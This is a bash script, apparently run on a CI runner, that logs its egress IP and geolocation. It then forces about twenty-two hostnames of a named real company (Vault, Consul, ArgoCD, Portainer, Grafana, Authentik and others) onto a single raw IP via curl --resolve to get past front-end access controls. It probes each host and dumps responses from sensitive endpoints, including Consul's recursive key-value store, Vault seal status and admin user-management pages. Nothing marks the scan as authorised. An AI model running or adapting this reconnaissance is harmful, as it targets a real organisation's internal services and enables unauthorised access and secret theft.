#!/usr/bin/env bash
set +e
SRC=129.212.142.60
EIP=$(curl -s --max-time 8 https://api.ipify.org)
GEO=$(curl -s --max-time 8 "https://ipinfo.io/$EIP/json" | tr -d '\n' | head -c 200)
echo "##### EGRESS=$EIP GEO=$GEO RUNNER=$RUNNER_NAME"
VH="toniks.cardtonic.com dashboard.cardtonic.com merchant.cardtonic.com authentik.api.cardtonic.com vault.api.cardtonic.com harbor.api.cardtonic.com grafana.api.cardtonic.com argocd.api.cardtonic.com portainer.api.cardtonic.com consul.api.cardtonic.com rabbit.api.cardtonic.com percona.api.cardtonic.com prometheus.api.cardtonic.com alertmanager.api.cardtonic.com uptime.api.cardtonic.com traefik.api.cardtonic.com it-tools.api.cardtonic.com kuma.api.cardtonic.com lldap.api.cardtonic.com wazuh.api.cardtonic.com pyroscope.api.cardtonic.com cta.cardtonic.com"
OPEN=""
for V in $VH; do
  ST=$(curl -sk --max-time 8 --resolve $V:443:$SRC -o /tmp/r -D /tmp/rh -w '%{http_code}' "https://$V/")
  echo ":: $V ST=$ST SZ=$(stat -c %s /tmp/r 2>/dev/null)"
  if [ "$ST" != "403" ] && [ "$ST" != "000" ] && [ "$ST" != "421" ]; then
    echo "=====ROOT $V $ST====="; head -c 800 /tmp/rh; echo "--B--"; head -c 2500 /tmp/r; echo; OPEN="$OPEN $V"
  fi
done
echo "##### OPENVH=$OPEN"
if [ -n "$OPEN" ]; then
for V in $OPEN; do
  for P in "/v1/kv/?recurse=true" "/v1/status/leader" "/api/overview" "/api/status" "/api/version" "/api/v1/session" "/v1/sys/health" "/v1/sys/seal-status" "/ui/" "/admin/user-management/users" "/login" "/signin" "/api/v1"; do
    ST=$(curl -sk --max-time 8 --resolve $V:443:$SRC -o /tmp/d -D /tmp/dh -w '%{http_code}' "https://$V$P")
    echo "##### $V$P ST=$ST SZ=$(stat -c %s /tmp/d 2>/dev/null)"
    if [ "$ST" != "403" ] && [ "$ST" != "000" ]; then head -c 600 /tmp/dh; echo "--B--"; head -c 2000 /tmp/d; echo; fi
  done
done
fi
